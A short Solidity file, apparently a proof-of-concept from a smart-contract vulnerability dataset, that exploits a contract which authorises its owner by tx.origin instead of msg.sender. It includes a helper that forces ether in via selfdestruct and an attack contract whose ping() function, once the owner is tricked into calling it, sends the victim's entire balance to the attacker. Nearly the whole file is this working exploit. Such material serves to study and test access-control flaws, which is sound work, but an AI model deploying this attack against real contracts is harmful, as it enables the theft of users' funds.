pragma solidity ^0.4.24;

import "../dataset/access_control/mycontract.sol";

// Helper used to force ether into MyContract (which has no payable fallback)
contract Funder {
    constructor(address target) public payable {
        selfdestruct(target);
    }
}

contract MyContractAttack {

    MyContract public victim;
    address public beneficiary;

    constructor(address _victim) public {
        victim = MyContract(_victim);
        beneficiary = msg.sender; // the attacker EOA that deployed this
    }

    // The owner is socially engineered into calling this function.
    // Because MyContract checks tx.origin (== owner) instead of msg.sender,
    // this call succeeds and drains the victim's balance to the attacker.
    function ping() public {
        victim.sendTo(beneficiary, address(victim).balance);
    }

    function () public payable {}
}
